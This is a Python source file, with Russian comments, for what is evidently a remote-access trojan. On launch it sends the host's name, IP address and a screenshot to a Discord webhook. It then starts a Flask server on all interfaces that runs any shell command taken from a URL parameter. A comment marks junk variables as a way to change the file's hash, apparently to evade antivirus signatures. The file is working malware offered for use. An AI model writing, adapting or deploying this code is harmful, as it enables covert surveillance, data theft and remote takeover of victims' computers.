from flask import Flask, request
import subprocess
import socket
import requests
from PIL import ImageGrab
import io

app = Flask(__name__)

# Изменяем хеш ;)
a = 10
b = "Hello"
c = 11.5
d = None

@app.route('/')
def index():
    command = request.args.get('command', '')
    output = ''
    
    try:
        # Выполняем команду и получаем результат
        output = subprocess.check_output(command, shell=True)
    except Exception as e:
        output = str(e)

    print(output)
    return output

def send_discord_message_with_screenshot():
    comp_name = socket.gethostname()
    IP = socket.gethostbyname(comp_name)
    discord_webhook_url = 'https://discordapp.com/api/webhooks/...'
    
    # Создаем скриншот
    screenshot = ImageGrab.grab()
    
    # Сохраняем скриншот в объект BytesIO
    img_byte_arr = io.BytesIO()
    screenshot.save(img_byte_arr, format='PNG')
    img_byte_arr.seek(0)

    # Подготавливаем сообщение
    message_data = {
        "content": f"[+] New connection: {comp_name}, {IP}"
    }

    # Отправляем текстовое сообщение
    requests.post(discord_webhook_url, data=message_data)

    # Отправляем скриншот
    files = {
        'file': ('screenshot.png', img_byte_arr, 'image/png')
    }
    
    requests.post(discord_webhook_url, files=files)

if __name__ == '__main__':
    send_discord_message_with_screenshot()
    
    app.run(host='0.0.0.0', port=5000)